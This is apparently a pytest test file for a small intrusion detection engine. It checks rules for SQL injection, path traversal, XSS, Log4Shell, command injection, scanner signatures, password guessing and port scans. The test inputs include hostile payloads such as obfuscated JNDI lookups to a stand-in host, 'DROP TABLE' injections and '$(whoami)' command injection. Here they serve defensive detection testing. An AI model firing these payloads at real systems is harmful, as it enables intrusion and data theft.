"""The intrusion detection rules."""

import time
from datetime import datetime, timedelta, timezone

import pytest

from conftest import ROOT
from ids import (
    IDS,
    Event,
    LogFollower,
    Rule,
    RuleError,
    check_log,
    load_rules,
    main,
    parse_log_line,
)

RULES = ROOT / "ids_config.yaml"
NOW = datetime(2027, 1, 1, 12, tzinfo=timezone.utc)


@pytest.fixture(scope="module")
def rules():
    return load_rules(RULES)


def fired(rules, text, source="http"):
    return {alert.rule_id for alert in IDS(rules).inspect(Event(source, text, "x"))}


@pytest.mark.parametrize(
    "request_line, rule",
    [
        ("GET /p?id=1' OR '1'='1", "TRD-1001"),
        ("GET /p?id=1%27%20UNION%20ALL%20SELECT%20null", "TRD-1001"),
        ("GET /p?id=1%2527%2520UNION%2520SELECT%2520x", "TRD-1001"),
        ("GET /p?id=1;DROP TABLE users", "TRD-1001"),
        ("GET /p?id=sleep(5)", "TRD-1001"),
        ("GET /..%2f..%2f..%2fetc%2fpasswd", "TRD-1002"),
        ("GET /?f=..\\..\\windows\\win.ini", "TRD-1002"),
        ("GET /?q=<script>alert(1)</script>", "TRD-1003"),
        ("GET /?q=<img src=x onerror=alert(1)>", "TRD-1003"),
        ("GET / ${jndi:ldap://x.example/a}", "TRD-1004"),
        ("GET / ${${lower:j}ndi:${lower:l}dap://x}", "TRD-1004"),
        ("GET / ${${::-j}${::-n}${::-d}${::-i}:ldap://x}", "TRD-1004"),
        ("GET / ${j${k8s:k5:-ND}i:ldap://x}", "TRD-1004"),
        ("GET / $%7B$%7Benv:X:-j%7Dndi:dns://x%7D", "TRD-1004"),
        ("GET /ping?h=1.1.1.1;cat /etc/hosts", "TRD-1005"),
        ("GET /ping?h=$(whoami)", "TRD-1005"),
        ("GET / sqlmap/1.9", "TRD-1006"),
        ("GET /.git/config", "TRD-1007"),
    ],
)
def test_attacks_are_recognised(rules, request_line, rule):
    assert rule in fired(rules, request_line)


@pytest.mark.parametrize(
    "request_line",
    [
        "GET /search?q=javascript+basics Mozilla/5.0",
        "GET /docs/union-select-committee",
        "GET /blog/how-to-drop-table-manners",
        "GET /a?x=1&y=2;z=3",
        "GET /shop?note=it's+or+x",
        "GET /environment/git-tutorial",
        "POST /api/login python-requests/2.34",
        "GET /cart?items=1,2,3&total=40",
        "GET /docs?template=${name}&next=${page}",
    ],
)
def test_ordinary_requests_are_not(rules, request_line):
    assert fired(rules, request_line) == set()


def test_rules_stay_fast_on_hostile_input(rules):
    for text in ("a" * 9000, "' or " * 900, "<a" + " " * 8000, "${" * 4000, ";" * 9000):
        start = time.perf_counter()
        fired(rules, text)
        assert time.perf_counter() - start < 0.5


def sign_in(engine, seconds, user, outcome="failure", ip="203.0.113.5"):
    event = Event(
        "auth",
        user,
        ip,
        {"outcome": outcome, "user": user},
        NOW + timedelta(seconds=seconds),
    )
    return [alert.rule_id for alert in engine.inspect(event)]


def test_guessing_needs_repeats_within_the_time_limit(rules):
    engine = IDS(rules)
    assert [sign_in(engine, n * 60, "root") for n in range(8)] == [[]] * 8
    engine = IDS(rules)
    results = [sign_in(engine, n, "root") for n in range(10)]
    assert results[4] == ["TRD-2001"] and results[9] == ["TRD-2001"]
    assert sum(results, []) == ["TRD-2001"] * 2


def test_guesses_are_counted_per_address(rules):
    engine = IDS(rules)
    for number in range(12):
        assert sign_in(engine, number, "root", ip=f"203.0.113.{number % 4}") == []


def test_spraying_and_takeover(rules):
    engine = IDS(rules)
    found = sum((sign_in(engine, n, user) for n, user in enumerate("abcde")), [])
    assert set(found) == {"TRD-2001", "TRD-2002"}
    assert sign_in(engine, 60, "e", "success", ip="198.51.100.1") == []
    assert sign_in(engine, 60, "e", "success") == ["TRD-2003"]
    assert sign_in(engine, 7200, "e", "success") == []


def test_port_scan(rules):
    def attempt(engine, port):
        fields = {"kind": "connection_attempt", "dst_port": port}
        return engine.inspect(Event("network", "", "203.0.113.5", fields, NOW))

    engine = IDS(rules)
    assert not any(attempt(engine, 443) for _ in range(100))
    found = [alert for port in range(1, 30) for alert in attempt(engine, port)]
    assert [alert.rule_id for alert in found] == ["TRD-3001"]


def test_log_lines():
    web = parse_log_line(
        '203.0.113.7 - - [30/Dec/2026:21:06:37 -0700] "GET /a HTTP/1.1" 200 5 "-" "x"'
    )
    assert (web.source, web.src_ip, web.at.hour) == ("http", "203.0.113.7", 21)
    ssh = parse_log_line(
        "2026-12-30T21:06:37+00:00 web sshd[1]: Failed password for invalid user bob "
        "from 2001:db8::5 port 22 ssh2"
    )
    assert ssh.fields["user"] == "bob" and ssh.src_ip == "2001:db8::5"
    assert ssh.fields["outcome"] == "failure"
    assert parse_log_line("   ") is None
    assert parse_log_line("disk full on 10.0.0.1").src_ip == "10.0.0.1"
    leap = parse_log_line("Feb 29 10:00:00 web app: x", NOW)
    assert (leap.at.year, leap.at.month) == (2024, 2)
    last_year = parse_log_line("Dec 31 10:00:00 web app: x", NOW)
    assert last_year.at.year == 2026


def test_checking_a_log_uses_its_own_times(rules):
    lines = [
        f"2026-12-30T21:{n:02}:00+00:00 h sshd[1]: Failed password for root from "
        "203.0.113.5 port 22 ssh2"
        for n in range(20)
    ]
    assert check_log(lines, rules)["alerts"] == []


def test_following_a_file(tmp_path):
    path = tmp_path / "app.log"
    path.write_text("old\n")
    follower = LogFollower(path)
    with open(path, "a") as file:
        file.write("one\ntw")
    assert follower.new_lines() == ["one"]
    with open(path, "a") as file:
        file.write("o\n")
    assert follower.new_lines() == ["two"]
    path.rename(tmp_path / "app.log.1")
    path.write_text("after rotation\n")
    assert follower.new_lines() == ["after rotation"]
    path.unlink()
    assert follower.new_lines() == [] and "Can't read" in follower.error


@pytest.mark.parametrize(
    "settings, problem",
    [
        ({"name": "x"}, "no id"),
        ({"id": "A"}, "needs a pattern"),
        ({"id": "A", "pattern": "("}, "broken"),
        ({"id": "A", "pattern": "x", "severity": "huge"}, "severity"),
        ({"id": "A", "pattern": "x", "sources": ["radio"]}, "unknown source"),
        ({"id": "A", "pattern": "x", "threshold": {"count": 2}}, "seconds"),
    ],
)
def test_mistakes_in_rules_are_explained(settings, problem):
    with pytest.raises(RuleError, match=problem):
        Rule(settings)


def test_custom_rules_with_a_matches_method():
    class Custom:
        def matches(self, traffic):
            return "kraken" in traffic

    engine = IDS()
    engine.add_rule(Custom())
    assert engine.detect("release the kraken") is True
    assert engine.detect("calm sea") is False


def test_command_line(capsys):
    sample = ROOT / "samples" / "web-server.log"
    assert main(["--config", str(RULES), "--check", str(sample)]) == 1
    assert "Log4Shell" in capsys.readouterr().out
    assert main(["--config", str(RULES)]) == 2  # nothing to watch
    assert main(["--config", "missing.yaml"]) == 2
